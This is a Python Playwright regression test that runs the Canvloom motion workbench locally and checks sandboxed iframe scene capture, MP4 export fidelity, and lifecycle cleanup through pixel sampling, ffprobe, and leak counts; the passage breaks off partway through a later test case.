#!/usr/bin/env python3
"""Real-Chromium behavioral regression tests for Motion isolated capture & lifecycle.

Tests the actual Canvloom workbench path (Go backend + Vite + motionExporter.ts +
canvloom-runtime.js inside sandbox="allow-scripts" iframes) across:
  1. Pure SVG scene
  2. Pure HTML/CSS scene
  3. Hybrid HTML + multiple SVGs scene
  4. Canvas 2D + HTML scene
  5. HTML + inline data-URI image/Logo scene
  6. Bundled hybrid examples (B02 ink-knowledge, B05 black-gold-corp) pixel fidelity
  7. MP4 export spec (ffprobe) + decoded MP4 frame content & motion delta
  8. Lifecycle & error cleanup (RAF stop on dispose, init failure leak, AbortSignal cancel)
"""

from __future__ import annotations

import base64
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.request
from pathlib import Path

from playwright.sync_api import sync_playwright

ROOT = Path(__file__).resolve().parents[1]
FRONTEND = ROOT / "frontend"
LOCAL_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

CSP_META = (
    "<meta http-equiv=\"Content-Security-Policy\" "
    "content=\"default-src 'none'; script-src 'self' 'unsafe-inline'; "
    "style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; "
    "font-src 'self' data:; media-src 'self' data: blob:; "
    "connect-src 'none'; frame-src 'none'; object-src 'none'; base-uri 'none'\" />"
)

RUNTIME_SCRIPTS = (
    '<script src="/motion/gsap.min.js"></script>\n'
    '<script src="/motion/canvloom-runtime.js"></script>\n'
    '<script src="/motion/canvloom-primitives.js"></script>'
)


def make_scene(style: str, body: str, script: str) -> str:
    return (
        "<!doctype html>\n<html lang=\"zh-CN\">\n<head>\n"
        f"{CSP_META}\n<meta charset=\"utf-8\">\n"
        f"<style>*{{box-sizing:border-box}}body{{margin:0;overflow:hidden}}{style}</style>\n"
        f"</head>\n<body>\n{body}\n{RUNTIME_SCRIPTS}\n"
        f"<script>\n(function(){{\n{script}\n}})();\n</script>\n</body>\n</html>"
    )


PURE_SVG_HTML = make_scene(
    "body{background:#10141c}#scene{width:100vw;height:100vh;display:block}",
    """<svg id="scene" viewBox="0 0 960 540" xmlns="http://www.w3.org/2000/svg">
      <rect width="960" height="540" fill="#10141c"/>
      <rect id="bar" x="80" y="180" width="220" height="180" fill="#22c55e"/>
    </svg>""",
    """const tl = gsap.timeline({paused:true});
    tl.to('#bar', {attr:{x:640}, duration:2, ease:'none'}, 0);
    window.CanvloomMotion.registerTimeline(tl, 2);""",
)

PURE_HTML_CSS = make_scene(
    """body{background:#0f172a;width:100vw;height:100vh;position:relative;font-family:sans-serif}
    #card{position:absolute;left:80px;top:140px;width:280px;height:240px;background:#ef4444;border-radius:12px;color:#fff;font-size:36px;font-weight:700;display:flex;align-items:center;justify-content:center}
    #badge{position:absolute;right:80px;top:140px;width:240px;height:240px;background:#3b82f6;border-radius:12px}""",
    '<div id="card">HTML</div><div id="badge"></div>',
    """const tl = gsap.timeline({paused:true});
    tl.to('#card', {x:260, duration:2, ease:'none'}, 0);
    window.CanvloomMotion.registerTimeline(tl, 2);""",
)

HYBRID_HTML_MULTI_SVG = make_scene(
    """body{background:#111827;width:100vw;height:100vh;position:relative}
    #left-html{position:absolute;left:4%;top:18%;width:25%;height:64%;background:#ef4444}
    #svg-one{position:absolute;left:37.5%;top:18%;width:25%;height:64%}
    #svg-two{position:absolute;left:71%;top:18%;width:25%;height:64%}""",
    """<div id="left-html"></div>
    <svg id="svg-one" viewBox="0 0 240 340"><rect width="240" height="340" fill="#2563eb"/></svg>
    <svg id="svg-two" viewBox="0 0 240 340"><rect width="240" height="340" fill="#16a34a"/></svg>""",
    """const tl = gsap.timeline({paused:true});
    tl.to('#left-html', {y:40, duration:2, ease:'none'}, 0)
      .to('#svg-two', {y:-40, duration:2, ease:'none'}, 0);
    window.CanvloomMotion.registerTimeline(tl, 2);""",
)

CANVAS_2D_HTML = make_scene(
    """body{background:#18181b;width:100vw;height:100vh;position:relative}
    #stage{position:absolute;inset:0;width:100%;height:100%;display:block}
    #html-tag{position:absolute;right:40px;top:40px;width:180px;height:100px;background:#06b6d4}""",
    '<canvas id="stage" width="960" height="540"></canvas><div id="html-tag"></div>',
    """const canvas = document.getElementById('stage');
    const ctx = canvas.getContext('2d');
    const state = { x: 80 };
    function draw() {
      ctx.fillStyle = '#18181b';
      ctx.fillRect(0, 0, 960, 540);
      ctx.fillStyle = '#f97316';
      ctx.fillRect(state.x, 180, 220, 220);
    }
    draw();
    const tl = gsap.timeline({paused:true});
    tl.to(state, {x:600, duration:2, ease:'none', onUpdate:draw}, 0);
    window.CanvloomMotion.registerTimeline(tl, 2);""",
)

# 1x1 solid magenta PNG data URI (stretched to 220x220 so color check is deterministic)
MAGENTA_PNG_DATA_URI = (
    "data:image/png;base64,"
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg=="
)

INLINE_IMAGE_HTML = make_scene(
    """body{background:#09090b;width:100vw;height:100vh;position:relative}
    #logo{position:absolute;left:100px;top:160px;width:220px;height:220px;display:block}
    #panel{position:absolute;right:100px;top:160px;width:260px;height:220px;background:#eab308}""",
    f'<img id="logo" src="{MAGENTA_PNG_DATA_URI}" alt="logo"/><div id="panel"></div>',
    """const tl = gsap.timeline({paused:true});
    tl.to('#logo', {x:120, duration:2, ease:'none'}, 0);
    window.CanvloomMotion.registerTimeline(tl, 2);""",
)


def wait_http(url: str, process: subprocess.Popen[str] | None = None, timeout: float = 45.0) -> None:
    deadline = time.monotonic() + timeout
    last_error = ""
    while time.monotonic() < deadline:
        try:
            with LOCAL_OPENER.open(url, timeout=2) as response:
                if response.status < 500:
                    return
        except (OSError, urllib.error.URLError) as error:
            last_error = str(error)
            if process is not None and process.poll() is not None:
                output = process.stdout.read() if process.stdout else ""
                raise RuntimeError(f"process exited while waiting for {url}: {output[-2000:]}")
        time.sleep(0.25)
    raise RuntimeError(f"timed out waiting for {url}: {last_error}")


def pick_free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def stop_process(process: subprocess.Popen[str] | None) -> None:
    if process is None or process.poll() is not None:
        return
    if os.name == "nt":
        subprocess.run(
            ["taskkill", "/PID", str(process.pid), "/T", "/F"],
            check=False, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
    else:
        process.terminate()
    try:
        process.wait(timeout=8)
    except subprocess.TimeoutExpired:
        process.kill()
        process.wait(timeout=8)


def check_rgb(actual: list[int], expected: tuple[int, int, int], tol: int = 38) -> bool:
    return all(abs(actual[i] - expected[i]) <= tol for i in range(3))


SAMPLE_PIXELS_JS = """async ({dataUrl, points}) => {
  const img = new Image();
  await new Promise((resolve, reject) => {
    img.onload = resolve;
    img.onerror = () => reject(new Error('Failed to decode frame image'));
    img.src = dataUrl;
  });
  const c = document.createElement('canvas');
  c.width = img.naturalWidth;
  c.height = img.naturalHeight;
  const ctx = c.getContext('2d');
  ctx.drawImage(img, 0, 0);
  const sampled = {};
  for (const [name, rx, ry] of points) {
    const px = Math.min(c.width - 1, Math.max(0, Math.round(rx * c.width)));
    const py = Math.min(c.height - 1, Math.max(0, Math.round(ry * c.height)));
    const d = ctx.getImageData(px, py, 1, 1).data;
    sampled[name] = [d[0], d[1], d[2]];
  }
  const full = ctx.getImageData(0, 0, c.width, c.height).data;
  let sum = 0;
  let sq = 0;
  const n = full.length / 4;
  for (let i = 0; i < full.length; i += 4) {
    const lum = 0.299 * full[i] + 0.587 * full[i + 1] + 0.114 * full[i + 2];
    sum += lum;
    sq += lum * lum;
  }
  const mean = sum / n;
  const stddev = Math.sqrt(Math.max(0, sq / n - mean * mean));
  return { width: c.width, height: c.height, stddev, sampled };
}"""


DIFF_FRAMES_JS = """async ({a, b}) => {
  const load = (src) => new Promise((resolve, reject) => {
    const img = new Image();
    img.onload = () => resolve(img);
    img.onerror = reject;
    img.src = src;
  });
  const [ia, ib] = await Promise.all([load(a), load(b)]);
  const w = Math.min(ia.naturalWidth, ib.naturalWidth);
  const h = Math.min(ia.naturalHeight, ib.naturalHeight);
  const ca = document.createElement('canvas'); ca.width = w; ca.height = h;
  const cb = document.createElement('canvas'); cb.width = w; cb.height = h;
  const ctxA = ca.getContext('2d'); ctxA.drawImage(ia, 0, 0, w, h);
  const ctxB = cb.getContext('2d'); ctxB.drawImage(ib, 0, 0, w, h);
  const da = ctxA.getImageData(0, 0, w, h).data;
  const db = ctxB.getImageData(0, 0, w, h).data;
  let diffSum = 0;
  for (let i = 0; i < da.length; i += 4) {
    diffSum += Math.abs(da[i] - db[i]) + Math.abs(da[i + 1] - db[i + 1]) + Math.abs(da[i + 2] - db[i + 2]);
  }
  return diffSum / (w * h * 3);
}"""


def run_all_checks(out_dir: Path | None = None) -> list[tuple[str, bool, str]]:
    go_bin = shutil.which("go")
    pnpm_bin = shutil.which("pnpm.cmd") or shutil.which("pnpm")
    if go_bin is None or pnpm_bin is None:
        raise RuntimeError("go and pnpm are required")

    backend_port = pick_free_port()
    frontend_port = pick_free_port()
    results: list[tuple[str, bool, str]] = []

    def record(name: str, ok: bool, detail: str) -> None:
        results.append((name, ok, detail))
        status = "PASS" if ok else "FAIL"
        print(f"[{status}] {name}: {detail}")

    with tempfile.TemporaryDirectory(prefix="canvloom-render-test-") as data_dir:
        data_path = Path(data_dir)
        env = {k: v for k, v in os.environ.items() if not k.startswith("CANVLOOM_")}
        env.update({
            "CANVLOOM_ENV": "test",
            "CANVLOOM_ADDR": f"127.0.0.1:{backend_port}",
            "CANVLOOM_DATA_DIR": data_dir,
            "CANVLOOM_DB_PATH": str(data_path / "test.sqlite"),
            "CANVLOOM_ASSETS_DIR": str(data_path / "assets"),
            "CANVLOOM_MASTER_KEY": "render-test-master-key-do-not-use-outside-test",
            "CANVLOOM_STATIC_DIR": "",
            "CANVLOOM_ALLOWED_ORIGIN": f"http://127.0.0.1:{frontend_port}",
        })
        server_binary = data_path / ("canvloom-render-test.exe" if os.name == "nt" else "canvloom-render-test")
        subprocess.run([go_bin, "build", "-o", str(server_binary), "./cmd/server"], cwd=ROOT, env=env, check=True)

        fe_env = env.copy()
        fe_env["CANVLOOM_VITE_API_TARGET"] = f"http://127.0.0.1:{backend_port}"

        backend = frontend = None
        backend_log = (data_path / "backend.log").open("w", encoding="utf-8")
        frontend_log = (data_path / "frontend.log").open("w", encoding="utf-8")
        try:
            backend = subprocess.Popen(
                [str(server_binary)], cwd=ROOT, env=env,
                stdout=backend_log, stderr=subprocess.STDOUT, text=True,
            )
            frontend = subprocess.Popen(
                [pnpm_bin, "exec", "vite", "--host", "127.0.0.1", "--strictPort", "--port", str(frontend_port)],
                cwd=FRONTEND, env=fe_env,
                stdout=frontend_log, stderr=subprocess.STDOUT, text=True,
            )
            wait_http(f"http://127.0.0.1:{backend_port}/api/v1/health", backend)
            wait_http(f"http://127.0.0.1:{frontend_port}/", frontend)

            with sync_playwright() as pw:
                browser = pw.chromium.launch(headless=True)
                page = browser.new_page(viewport={"width": 1280, "height": 720})
                page.goto(f"http://127.0.0.1:{frontend_port}/", wait_until="domcontentloaded", timeout=30_000)
                page.wait_for_timeout(500)

                def capture_keyframes(html: str, duration: float = 2.0, spec=None):
                    return page.evaluate(
                        """async ({html, duration, spec}) => {
                          const {captureMotionKeyframes} = await import('/src/features/motion/motionExporter.ts');
                          const sandboxes = [];
                          const obs = (e) => {
                            const f = Array.from(document.querySelectorAll('iframe')).find(x => x.contentWindow === e.source);
                            if (f && e.data?.type === 'canvloom-ready') {
                              sandboxes.push({sandbox: f.getAttribute('sandbox'), origin: e.origin});
                            }
                          };
                          window.addEventListener('message', obs);
                          try {
                            const frames = await captureMotionKeyframes({html, durationSec: duration, aspectRatio: '16:9', spec});
                            return { ok: true, frames, sandboxes, remainingIframes: document.querySelectorAll('iframe').length };
                          } catch (err) {
                            return { ok: false, error: String(err), sandboxes, remainingIframes: document.querySelectorAll('iframe').length };
                          } finally {
                            window.removeEventListener('message', obs);
                          }
                        }""",
                        {"html": html, "duration": duration, "spec": spec},
                    )

                def save_if_requested(name: str, data_url: str) -> None:
                    if out_dir is None:
                        return
                    out_dir.mkdir(parents=True, exist_ok=True)
                    _, b64 = data_url.split(",", 1)
                    (out_dir / f"{name}.jpg").write_bytes(base64.b64decode(b64))

                # 1. Pure SVG
                r1 = capture_keyframes(PURE_SVG_HTML, 2.0)
                if not r1["ok"]:
                    record("pure-svg", False, r1["error"])
                else:
                    save_if_requested("pure-svg-0", r1["frames"][0]["dataUrl"])
                    save_if_requested("pure-svg-3", r1["frames"][-1]["dataUrl"])
                    s0 = page.evaluate(SAMPLE_PIXELS_JS, {"dataUrl": r1["frames"][0]["dataUrl"], "points": [("left", 0.25, 0.5), ("right", 0.80, 0.5)]})
                    s3 = page.evaluate(SAMPLE_PIXELS_JS, {"dataUrl": r1["frames"][-1]["dataUrl"], "points": [("left", 0.25, 0.5), ("right", 0.80, 0.5)]})
                    delta = page.evaluate(DIFF_FRAMES_JS, {"a": r1["frames"][0]["dataUrl"], "b": r1["frames"][-1]["dataUrl"]})
                    ok = (
                        check_rgb(s0["sampled"]["left"], (34, 197, 94))
                        and check_rgb(s3["sampled"]["right"], (34, 197, 94))
                        and delta > 5.0
                        and all(s["sandbox"] == "allow-scripts" and s["origin"] == "null" for s in r1["sandboxes"])
                        and r1["remainingIframes"] == 0
                    )
                    record("pure-svg", ok, f"s0={s0['sampled']} s3={s3['sampled']} delta={delta:.1f} sandboxes={r1['sandboxes']}")

                # 2. Pure HTML/CSS
                r2 = capture_keyframes(PURE_HTML_CSS, 2.0)
                if not r2["ok"]:
                    record("pure-html-css", False, r2["error"])
                else:
                    save_if_requested("pure-html-0", r2["frames"][0]["dataUrl"])
                    save_if_requested("pure-html-3", r2["frames"][-1]["dataUrl"])
                    s0 = page.evaluate(SAMPLE_PIXELS_JS, {"dataUrl": r2["frames"][0]["dataUrl"], "points": [("red", 0.24, 0.5), ("blue", 0.78, 0.5)]})
                    delta = page.evaluate(DIFF_FRAMES_JS, {"a": r2["frames"][0]["dataUrl"], "b": r2["frames"][-1]["dataUrl"]})
                    ok = (
                        check_rgb(s0["sampled"]["red"], (239, 68, 68))
                        and check_rgb(s0["sampled"]["blue"], (59, 130, 246))
                        and delta > 3.0
                        and r2["remainingIframes"] == 0
                    )
                    record("pure-html-css", ok, f"s0={s0['sampled']} delta={delta:.1f} stddev={s0['stddev']:.1f}")

                # 3. Hybrid HTML + Multiple SVGs
                r3 = capture_keyframes(HYBRID_HTML_MULTI_SVG, 2.0)
                if not r3["ok"]:
                    record("hybrid-html-multi-svg", False, r3["error"])
                else:
                    save_if_requested("hybrid-0", r3["frames"][0]["dataUrl"])
                    s0 = page.evaluate(
                        SAMPLE_PIXELS_JS,
                        {"dataUrl": r3["frames"][0]["dataUrl"], "points": [("html_red", 0.16, 0.5), ("svg1_blue", 0.50, 0.5), ("svg2_green", 0.83, 0.5)]},
                    )
                    delta = page.evaluate(DIFF_FRAMES_JS, {"a": r3["frames"][0]["dataUrl"], "b": r3["frames"][-1]["dataUrl"]})
                    ok = (
                        check_rgb(s0["sampled"]["html_red"], (239, 68, 68))
                        and check_rgb(s0["sampled"]["svg1_blue"], (37, 99, 235))
                        and check_rgb(s0["sampled"]["svg2_green"], (22, 163, 74))
                        and delta > 1.0
                    )
                    record("hybrid-html-multi-svg", ok, f"s0={s0['sampled']} delta={delta:.1f}")

                # 4. Canvas 2D + HTML
                r4 = capture_keyframes(CANVAS_2D_HTML, 2.0)
                if not r4["ok"]:
                    record("canvas-2d-hybrid", False, r4["error"])
                else:
                    save_if_requested("canvas-0", r4["frames"][0]["dataUrl"])
                    save_if_requested("canvas-3", r4["frames"][-1]["dataUrl"])
                    s0 = page.evaluate(SAMPLE_PIXELS_JS, {"dataUrl": r4["frames"][0]["dataUrl"], "points": [("canvas_left", 0.25, 0.55), ("html_cyan", 0.86, 0.16)]})
                    s3 = page.evaluate(SAMPLE_PIXELS_JS, {"dataUrl": r4["frames"][-1]["dataUrl"], "points": [("canvas_right", 0.72, 0.55), ("html_cyan", 0.86, 0.16)]})
                    delta = page.evaluate(DIFF_FRAMES_JS, {"a": r4["frames"][0]["dataUrl"], "b": r4["frames"][-1]["dataUrl"]})
                    ok = (
                        check_rgb(s0["sampled"]["canvas_left"], (249, 115, 22))
                        and check_rgb(s3["sampled"]["canvas_right"], (249, 115, 22))
                        and check_rgb(s0["sampled"]["html_cyan"], (6, 182, 212))
                        and delta > 4.0
                    )
                    record("canvas-2d-hybrid", ok, f"s0={s0['sampled']} s3={s3['sampled']} delta={delta:.1f}")

                # 5. HTML + inline data-URI image/Logo
                r5 = capture_keyframes(INLINE_IMAGE_HTML, 2.0)
                if not r5["ok"]:
                    record("inline-image-logo", False, r5["error"])
                else:
                    save_if_requested("image-0", r5["frames"][0]["dataUrl"])
                    s0 = page.evaluate(SAMPLE_PIXELS_JS, {"dataUrl": r5["frames"][0]["dataUrl"], "points": [("img_red", 0.24, 0.5), ("html_yellow", 0.76, 0.5)]})
                    delta = page.evaluate(DIFF_FRAMES_JS, {"a": r5["frames"][0]["dataUrl"], "b": r5["frames"][-1]["dataUrl"]})
                    ok = (
                        check_rgb(s0["sampled"]["img_red"], (255, 0, 0))
                        and check_rgb(s0["sampled"]["html_yellow"], (234, 179, 8))
                        and delta > 1.5
                    )
                    record("inline-image-logo", ok, f"s0={s0['sampled']} delta={delta:.1f}")

                # 6. Bundled hybrid examples pixel fidelity (B02 ink-knowledge & B05 black-gold-corp)
                for ex_id, check_box in (
                    ("ink-knowledge", (0.31, 0.40, 0.53, 0.62, "dark_text")),
                    ("black-gold-corp", (0.08, 0.30, 0.45, 0.60, "gold_text")),
                ):
                    ex_html = (ROOT / f"frontend/public/motion/examples/generated/{ex_id}.html").read_text(encoding="utf-8")
                    ex_spec = json.loads((ROOT / f"frontend/public/motion/examples/generated/{ex_id}.json").read_text(encoding="utf-8"))["spec"]
                    rex = capture_keyframes(ex_html, 8.0, ex_spec)
                    if not rex["ok"]:
                        record(f"bundled-{ex_id}", False, rex["error"])
                    else:
                        # keyframe index 2 is mid-scene (~2.4s-3.15s) where main HTML typography is visible
                        mid_frame = rex["frames"][2]["dataUrl"]
                        save_if_requested(f"bundled-{ex_id}-mid", mid_frame)
                        save_if_requested(f"bundled-{ex_id}-end", rex["frames"][-1]["dataUrl"])
                        x0, y0, x1, y1, mode = check_box
                        region_stats = page.evaluate(
                            """async ({dataUrl, x0, y0, x1, y1}) => {
                              const img = new Image();
                              await new Promise((res, rej) => { img.onload = res; img.onerror = rej; img.src = dataUrl; });
                              const c = document.createElement('canvas'); c.width = img.naturalWidth; c.height = img.naturalHeight;
                              const ctx = c.getContext('2d'); ctx.drawImage(img, 0, 0);
                              const sx = Math.round(x0 * c.width), sy = Math.round(y0 * c.height);
                              const sw = Math.max(1, Math.round((x1 - x0) * c.width)), sh = Math.max(1, Math.round((y1 - y0) * c.height));
                              const d = ctx.getImageData(sx, sy, sw, sh).data;
                              let darkPx = 0, brightPx = 0, total = sw * sh;
                              for (let i = 0; i < d.length; i += 4) {
                                const lum = 0.299 * d[i] + 0.587 * d[i + 1] + 0.114 * d[i + 2];
                                if (lum < 90) darkPx++;
                                if (lum > 140) brightPx++;
                              }
                              return { darkRatio: darkPx / total, brightRatio: brightPx / total };
                            }""",
                            {"dataUrl": mid_frame, "x0": x0, "y0": y0, "x1": x1, "y1": y1},
                        )
                        end_delta = page.evaluate(DIFF_FRAMES_JS, {"a": rex["frames"][0]["dataUrl"], "b": rex["frames"][-1]["dataUrl"]})
                        if mode == "dark_text":
                            ok = region_stats["darkRatio"] > 0.04 and end_delta > 4.0
                        else:
                            ok = region_stats["brightRatio"] > 0.05 and end_delta > 3.0
                        record(f"bundled-{ex_id}", ok, f"region={region_stats} end_delta={end_delta:.1f}")

                # 7. MP4 export content & ffprobe verification on hybrid scene
                mp4_res = page.evaluate(
                    """async ({html}) => {
                      const {exportMotionVideo} = await import('/src/features/motion/motionExporter.ts');
                      try {
                        const out = await exportMotionVideo({html, durationSec: 2, aspectRatio: '16:9', title: 'hybrid-mp4-test', profile: '540p24'});
                        return { ok: true, out, remainingIframes: document.querySelectorAll('iframe').length };
                      } catch (err) {
                        return { ok: false, error: String(err), remainingIframes: document.querySelectorAll('iframe').length };
                      }
                    }""",
                    {"html": HYBRID_HTML_MULTI_SVG},
                )
                if not mp4_res["ok"]:
                    record("hybrid-mp4-export", False, mp4_res["error"])
                else:
                    video_url = f"http://127.0.0.1:{frontend_port}{mp4_res['out']['downloadUrl']}"
                    mp4_path = data_path / "hybrid.mp4"
                    mp4_path.write_bytes(LOCAL_OPENER.open(video_url, timeout=20).read())
                    if out_dir is not None:
                        out_dir.mkdir(parents=True, exist_ok=True)
                        shutil.copy2(mp4_path, out_dir / "hybrid.mp4")
                    probe_raw = subprocess.check_output(
                        ["ffprobe", "-v", "error", "-count_frames", "-show_entries",
                         "stream=codec_name,width,height,r_frame_rate,nb_read_frames:format=duration",
                         "-of", "json", str(mp4_path)],
                        text=True,
                    )
                    probe = json.loads(probe_raw)
                    st = probe["streams"][0]
                    # Decode frame 0 and last frame from MP4 via ffmpeg to verify non-blank content
                    f0_path = data_path / "mp4_f0.jpg"
                    fl_path = data_path / "mp4_fl.jpg"
                    subprocess.run(["ffmpeg", "-y", "-v", "error", "-i", str(mp4_path), "-vf", "select=eq(n\\,0)", "-vframes", "1", str(f0_path)], check=True)
                    subprocess.run(["ffmpeg", "-y", "-v", "error", "-sseof", "-0.1", "-i", str(mp4_path), "-vframes", "1", str(fl_path)], check=True)
                    f0_uri = "data:image/jpeg;base64," + base64.b64encode(f0_path.read_bytes()).decode("ascii")
                    fl_uri = "data:image/jpeg;base64," + base64.b64encode(fl_path.read_bytes()).decode("ascii")
                    s_mp4 = page.evaluate(
                        SAMPLE_PIXELS_JS,
                        {"dataUrl": f0_uri, "points": [("html_red", 0.16, 0.5), ("svg1_blue", 0.50, 0.5), ("svg2_green", 0.83, 0.5)]},
                    )
                    mp4_delta = page.evaluate(DIFF_FRAMES_JS, {"a": f0_uri, "b": fl_uri})
                    ok = (
                        st["codec_name"] == "h264"
                        and st["width"] == 960
                        and st["height"] == 540
                        and st["r_frame_rate"] == "24/1"
                        and int(st["nb_read_frames"]) == 48
                        and check_rgb(s_mp4["sampled"]["html_red"], (239, 68, 68))
                        and check_rgb(s_mp4["sampled"]["svg1_blue"], (37, 99, 235))
                        and check_rgb(s_mp4["sampled"]["svg2_green"], (22, 163, 74))
                        and mp4_delta > 1.0
                        and mp4_res["remainingIframes"] == 0
                    )
                    record("hybrid-mp4-export", ok, f"stream={st} sampled={s_mp4['sampled']} mp4_delta={mp4_delta:.1f}")

                # 8a. RAF loop stops after dispose()
                raf_res = page.evaluate(
                    """async () => {
                      const runtimeSrc = await (await fetch('/motion/canvloom-runtime.js')).text();
                      const gsapSrc = await (await fetch('/motion/gsap.min.js')).text();
                      const iframe = document.createElement('iframe');
                      iframe.setAttribute('sandbox', 'allow-scripts');
                      iframe.style.cssText = 'position:fixed;left:0;top:0;width:320px;height:180px;border:0;opacity:0.05;pointer-events:none';
                      document.body.appendChild(iframe);
                      const doc = `<!doctype html><html><body>
                        <script>
                          window.__rafCount = 0;
                          const origRaf = window.requestAnimationFrame.bind(window);
                          window.requestAnimationFrame = function(cb) {
                            window.__rafCount++;
                            return origRaf(cb);
                          };
                        <\\/script>
                        <script>${gsapSrc}<\\/script>
                        <script>${runtimeSrc}<\\/script>
                        <script>
                          const tl = gsap.timeline({paused:true});
                          tl.to({}, {duration: 2});
                          const ctrl = window.CanvloomMotion.registerTimeline(tl, 2);
                          setTimeout(() => {
                            ctrl.dispose();
                            const afterDispose = window.__rafCount;
                            setTimeout(() => {
                              window.parent.postMessage({type:'raf-test', afterDispose, later: window.__rafCount}, '*');
                            }, 180);
                          }, 80);
                        <\\/script>
                      </body></html>`;
                      try {
                        return await new Promise((resolve, reject) => {
                          const t = setTimeout(() => reject(new Error('RAF test timeout')), 5000);
                          const onMsg = (e) => {
                            if (e.source === iframe.contentWindow && e.data?.type === 'raf-test') {
                              clearTimeout(t);
                              window.removeEventListener('message', onMsg);
                              resolve(e.data);
                            }
                          };
                          window.addEventListener('message', onMsg);
                          iframe.srcdoc = doc;
                        });
                      } finally {
                        iframe.remove();
                      }
                    }"""
                )
                raf_delta = raf_res["later"] - raf_res["afterDispose"]
                record("raf-stops-on-dispose", raf_delta <= 1, f"afterDispose={raf_res['afterDispose']} later={raf_res['later']} delta={raf_delta}")

                # 8b. Init failure (trusted script fetch 500) must not leak iframe or message listener
                page.route("**/motion/canvloom-primitives.js", lambda route: route.fulfill(status=500, body="simulated failure"))
                leak_res = page.evaluate(
                    """async ({html}) => {
                      const beforeIframes = document.querySelectorAll('iframe').length;
                      const origAdd = window.addEventListener.bind(window);
                      const origRem = window.removeEventListener.bind(window);
                      let added = 0, removed = 0;
                      window.addEventListener = function(type, ...rest) {
                        if (type === 'message') added++;
                        return origAdd(type, ...rest);
                      };
                      window.removeEventListener = function(type, ...rest) {
                        if (type === 'message') removed++;
                        return origRem(type, ...rest);
                      };
                      try {
                        const {captureMotionKeyframes} = await import('/src/features/motion/motionExporter.ts');
                        let errMsg = null;
                        try {
                          await captureMotionKeyframes({html, durationSec: 2, aspectRatio: '16:9'});
                        } catch (err) {
                          errMsg = String(err);
                        }
                        return {
                          errMsg,
                          leakedIframes: document.querySelectorAll('iframe').length - beforeIframes,
                          leakedListeners: added - removed,
                        };
                      } finally {
                        window.addEventListener = origAdd;
                        window.removeEventListener = origRem;
                      }
                    }""",
                    {"html": PURE_SVG_HTML},
                )
                page.unroute("**/motion/canvloom-primitives.js")
                ok_leak = (
                    leak_res["errMsg"] is not None
                    and leak_res["leakedIframes"] == 0
                    and leak_res["leakedListeners"] == 0
                )
                record("init-failure-no-leak", ok_leak, f"{leak_res}")

                # 8c. AbortSignal cancellation (pre-aborted) cleans up iframe & listeners
                cancel_res = page.evaluate(
                    """async ({html}) => {
                      const {captureMotionKeyframes} = await import('/src/features/motion/motionExporter.ts');
                      const beforeIframes = document.querySelectorAll('iframe').length;
                      const ctrl = new AbortController();
                      ctrl.abort();
                      let errName = null;
                      try {
                        await captureMotionKeyframes({html, durationSec: 2, aspectRatio: '16:9', signal: ctrl.signal});
                      } catch (err) {
                        errName = err?.name || String(err);
                      }
                      return { errName, leakedIframes: document.querySelectorAll('iframe').length - beforeIframes };
                    }""",
                    {"html": PURE_SVG_HTML},
                )
                ok_cancel = cancel_res["errName"] == "AbortError" and cancel_res["leakedIframes"] == 0
                record("abort-cancel-cleanup", ok_cancel, f"{cancel_res}")

                # 8d. Mid-capture AbortSignal cancellation cleans up iframe & message listeners
                mid_cancel_res = page.evaluate(
                    """async ({html}) => {
                      const beforeIframes = document.querySelectorAll('iframe').length;
                      const origAdd = window.addEventListener.bind(window);
                      const origRem = window.removeEventListener.bind(window);
                      let added = 0, removed = 0;
                      window.addEventListener = function(type, ...rest) {
                        if (type === 'message') added++;
                        return origAdd(type, ...rest);
                      };
                      window.removeEventListener = function(type, ...rest) {
                        if (type === 'message') removed++;
                        return origRem(type, ...rest);
                      };
                      try {
                        const {exportMotionVideo} = await import('/src/features/motion/motionExporter.ts');
                        const ctrl = new AbortController();
                        let progressCalls = 0;
                        let errName = null;
                        try {
                          await exportMotionVideo({
                            html, durationSec: 2, aspectRatio: '16:9',
                            title: 'mid-abort-test', profile: '540p24',
                            signal: ctrl.signal,
                            onProgress: (_pct, stage) => {
                              progressCalls++;
                              if (stage === 'capture' && progressCalls >= 2 && !ctrl.signal.aborted) {
                                ctrl.abort();
                              }
                            },
                          });
                        } catch (err) {
                          errName = err?.name || String(err);
                        }
                        return {
                          errName,
                          progressCalls,
                          leakedIframes: document.querySelectorAll('iframe').length - beforeIframes,
                          leakedListeners: added - removed,
                        };
                      } finally {
                        window.addEventListener = origAdd;
                        window.removeEventListener = origRem;
                      }
                    }""",
                    {"html": HYBRID_HTML_MULTI_SVG},
                )
                ok_mid_cancel = (
                    mid_cancel_res["errName"] == "AbortError"
                    and mid_cancel_res["progressCalls"] >= 2
                    and mid_cancel_res["leakedIframes"] == 0
                    and mid_cancel_res["leakedListeners"] == 0
                )
                record("mid-capture-abort-cleanup", ok_mid_cancel, f"{mid_cancel_res}")

                # 13. Q2 Event-Aware Keyframe Sampling + Blank Frame Detection
                blank_html = """<!doctype html><html><head>
                <meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'unsafe-inline'; img-src 'self' data: blob:; connect-src 'none';">
                <script src="/motion/gsap.min.js"></script><script src="/motion/canvloom-runtime.js"></script>
                <style>html,body{margin:0;width:100%;height:100%;background:#000000;overflow:hidden;}</style>
                </head><body><script>const tl=gsap.timeline({paused:true});tl.to({},{duration:2});window.CanvloomMotion.registerTimeline(tl,2);</script></body></html>"""
                q2_spec = {
                    "scenes": [
                        {"id": "s01", "start": 0, "end": 1.0, "visual": "Hero opening"},
                        {"id": "s02", "start": 1.0, "end": 2.0, "visual": "Explode layers zoom"},
                    ]
                }
                ev_res = page.evaluate(
                    """async ({richHtml, blankHtml, spec}) => {
                      const {captureEventAwareKeyframes} = await import('/src/features/motion/motionExporter.ts');
                      const rich = await captureEventAwareKeyframes({
                        html: richHtml, durationSec: 2, aspectRatio: '16:9', spec, mode: 'standard'
                      });
                      const blank = await captureEventAwareKeyframes({
                        html: blankHtml, durationSec: 2, aspectRatio: '16:9', spec, mode: 'standard'
                      });
                      return {
                        richStatus: rich.status,
                        richCount: rich.frames.length,
